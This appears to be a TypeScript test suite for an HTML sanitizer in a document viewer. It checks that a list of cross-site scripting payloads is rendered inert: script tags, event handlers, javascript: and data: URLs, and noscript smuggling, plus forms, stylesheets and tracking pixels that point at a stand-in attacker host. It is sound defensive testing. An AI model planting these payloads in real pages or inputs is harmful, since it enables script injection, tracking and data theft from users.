import assert from 'node:assert/strict'
import test from 'node:test'
import { ProcessingError } from '../errors'
import { VIEWER_UNSAFE_MESSAGE } from './messages'
import { isSafeImageUrl, isSafeLinkUrl, sanitizeDocumentHtml } from './sanitize'
import { assertInert, parseFragment, testWindow } from './test-dom'

/**
 * The sanitizer's contract, checked against the payload set the security spec
 * names, plus the adjacent cases a blocklist would have missed.
 *
 * The assertions run on the *parsed output*, not on the input string: a check that
 * greps for `<script>` can be defeated by quoting, and a check that greps for
 * `onerror` matches an attribute value that merely mentions the word. So every
 * assertion below re-parses the sanitized markup with a DOM and inspects it.
 */

const window = testWindow()

const parse = parseFragment

function sanitize(dirty: string) {
  return sanitizeDocumentHtml(dirty, { window })
}

/** Payloads from the security spec §25, plus the adjacent shapes. */
const HTML_PAYLOADS: Array<[string, string]> = [
  ['script element', '<script>alert(document.domain)</script>'],
  ['script with attributes', '<script type="text/javascript" src="https://attacker.example/x.js"></script>'],
  ['img onerror', '<img src=x onerror=alert(document.domain)>'],
  ['img onerror with mixed case', '<IMG SRC=x OnErRoR=alert(document.domain)>'],
  ['svg onload', '<svg onload=alert(document.domain)></svg>'],
  ['svg with script child', '<svg><script>alert(1)</script></svg>'],
  ['iframe with javascript URL', '<iframe src="javascript:alert(document.domain)"></iframe>'],
  ['iframe to a third party', '<iframe src="https://attacker.example"></iframe>'],
  ['anchor with javascript URL', '<a href="javascript:alert(document.domain)">X</a>'],
  ['anchor with vbscript URL', '<a href="vbscript:msgbox(1)">X</a>'],
  ['anchor with file URL', '<a href="file:///etc/passwd">X</a>'],
  ['anchor with data URL', '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">X</a>'],
  ['anchor with entity-obfuscated scheme', '<a href="java&#115;cript:alert(1)">X</a>'],
  ['anchor with a newline in the scheme', '<a href="java\nscript:alert(1)">X</a>'],
  ['object with javascript data', '<object data="javascript:alert(document.domain)"></object>'],
  ['embed', '<embed src="https://attacker.example/x.swf">'],
  ['applet', '<applet code="Evil.class"></applet>'],
  ['form posting to a third party', '<form action="https://attacker.example"><input name="x"></form>'],
  ['base tag', '<base href="https://attacker.example/">'],
  ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://attacker.example">'],
  ['link stylesheet', '<link rel="stylesheet" href="https://attacker.example/x.css">'],
  ['style element with import', '<style>@import url("https://attacker.example/x.css");</style>'],
  ['style element with url()', '<style>body{background:url("https://attacker.example/p")}</style>'],
  ['inline style attribute', '<div style="background:url(https://attacker.example/p)">text</div>'],
  ['inline style with expression', '<div style="width:expression(alert(1))">text</div>'],
  ['img srcset', '<img srcset="https://attacker.example/a.png 1x" src="x.png">'],
  ['remote tracking pixel', '<img src="https://attacker.example/pixel" alt="t">'],
  ['svg payload as an image source', '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">'],
  ['javascript URL on a non-anchor element', '<div href="javascript:alert(1)">x</div>'],
  ['event handler on a table cell', '<table><tr><td onclick="alert(1)">c</td></tr></table>'],
  ['event handler on a heading', '<h1 onmouseover="alert(1)">t</h1>'],
  ['marquee', '<marquee onstart="alert(1)">x</marquee>'],
  ['noscript smuggling', '<noscript><p title="</noscript><img src=x onerror=alert(1)>">x</p></noscript>'],
  ['template element', '<template><script>alert(1)</script></template>'],
  ['unknown element', '<my-widget onclick="alert(1)">x</my-widget>'],
]

for (const [label, payload] of HTML_PAYLOADS) {
  test(`neutralizes HTML payload: ${label}`, () => {
    const { html } = sanitize(payload)
    assertInert(html, label)
  })
}

test('keeps the document structure a reader needs', () => {
  const { html } = sanitize(
    '<h1>Title</h1><p>Body with <strong>bold</strong> and <em>italic</em>.</p>'
    + '<ul><li>one</li><li>two</li></ul><table><tr><th>h</th><td>d</td></tr></table>'
    + '<pre><code>const x = 1</code></pre><blockquote>quote</blockquote>',
  )
  const document = parse(html)
  assert.equal(document.querySelector('h1')?.textContent, 'Title')
  assert.equal(document.querySelector('strong')?.textContent, 'bold')
  assert.equal(document.querySelectorAll('li').length, 2)
  assert.equal(document.querySelector('th')?.textContent, 'h')
  assert.equal(document.querySelector('pre code')?.textContent, 'const x = 1')
  assert.equal(document.querySelector('blockquote')?.textContent, 'quote')
})

test('keeps safe raster data images', () => {
  const png = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='
  const { html } = sanitize(`<p><img src="${png}" alt="dot"></p>`)
  const document = parse(html)
  assert.equal(document.querySelector('img')?.getAttribute('src'), png)
  assert.equal(document.querySelector('img')?.getAttribute('alt'), 'dot')
})

test('replaces a refused image with an inert placeholder', () => {
  const { html } = sanitize(
    '<img src="https://attacker.example/pixel"><img src="data:image/svg+xml;base64,PHN2Zy8+">',
  )
  const document = parse(html)
  assert.equal(document.querySelectorAll('img').length, 0)
  assert.equal(document.querySelectorAll('.dv-media-blocked').length, 2)
  assertInert(html, 'blocked images')
})

test('a refused image keeps no trace of its URL', () => {
  const { html } = sanitize('<img src="https://attacker.example/pixel?token=secret">')
  assert.doesNotMatch(html, /attacker\.example/)
})

test('collects safe links and hands them to the parent, deduplicated', () => {
  const { html, links } = sanitize(
    '<a href="https://example.com/a">one</a><a href="https://example.com/a">again</a>'
    + '<a href="http://example.com/b">two</a><a href="mailto:hi@example.com">mail</a>'
    + '<a href="javascript:alert(1)">bad</a><a href="/relative">relative</a>'
    + '<a href="tel:+10000000000">tel</a>',
  )
  assert.deepEqual(links, ['https://example.com/a', 'http://example.com/b', 'mailto:hi@example.com'])
  const document = parse(html)
  // The anchor text survives so the reader can still see what was written.
  assert.equal(document.querySelectorAll('a').length, 7)
  assert.equal(document.querySelectorAll('a[href]').length, 0)
  // The safe targets are recorded as a title, for hover and for copy.
  assert.equal(document.querySelector('a')?.getAttribute('title'), 'https://example.com/a')
})

test('link policy', () => {
  for (const url of ['https://example.com', 'http://example.com', 'mailto:a@b.example', 'HTTPS://EXAMPLE.COM']) {
    assert.equal(isSafeLinkUrl(url), true, url)
  }
  for (const url of [
    'javascript:alert(1)', 'JaVaScRiPt:alert(1)', 'java\nscript:alert(1)', 'vbscript:msgbox(1)',
    'file:///etc/passwd', 'data:text/html,<script>alert(1)</script>', 'blob:https://x/y',
    '/relative', 'relative/path', '#fragment', '//example.com', 'tel:+10000000000', '',
  ]) {
    assert.equal(isSafeLinkUrl(url), false, url)
  }
})

test('image policy', () => {
  assert.equal(isSafeImageUrl('blob:https://webify.tools/1234'), true)
  assert.equal(isSafeImageUrl('data:image/png;base64,iVBORw0KGgo='), true)
  assert.equal(isSafeImageUrl('data:image/jpeg;base64,/9j/4AAQ'), true)
  assert.equal(isSafeImageUrl('data:image/webp;base64,UklGRg=='), true)
  for (const url of [
    'https://attacker.example/pixel',
    'http://attacker.example/pixel',
    '//attacker.example/pixel',
    'data:image/svg+xml;base64,PHN2Zy8+',
    'data:image/svg+xml,<svg onload=alert(1)>',
    'data:text/html;base64,PHNjcmlwdD4=',
    'data:image/png;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==;',
    'file:///etc/passwd',
    '/local.png',
  ]) {
    assert.equal(isSafeImageUrl(url), false, url)
  }
})

test('an empty document sanitizes to nothing rather than failing', () => {
  assert.deepEqual(sanitize(''), { html: '', links: [] })
})

test('fails closed when no DOM is available', () => {
  assert.throws(
    () => sanitizeDocumentHtml('<p>x</p>', { window: undefined as never }),
    (error: unknown) => error instanceof ProcessingError
      && error.code === 'processing-failed'
      && error.message === VIEWER_UNSAFE_MESSAGE,
  )
})

test('the custom placeholder copy is used verbatim', () => {
  const { html } = sanitizeDocumentHtml('<img src="https://attacker.example/p">', {
    window,
    blockedImageText: 'Image blocked for privacy',
  })
  assert.match(html, /Image blocked for privacy/)
})
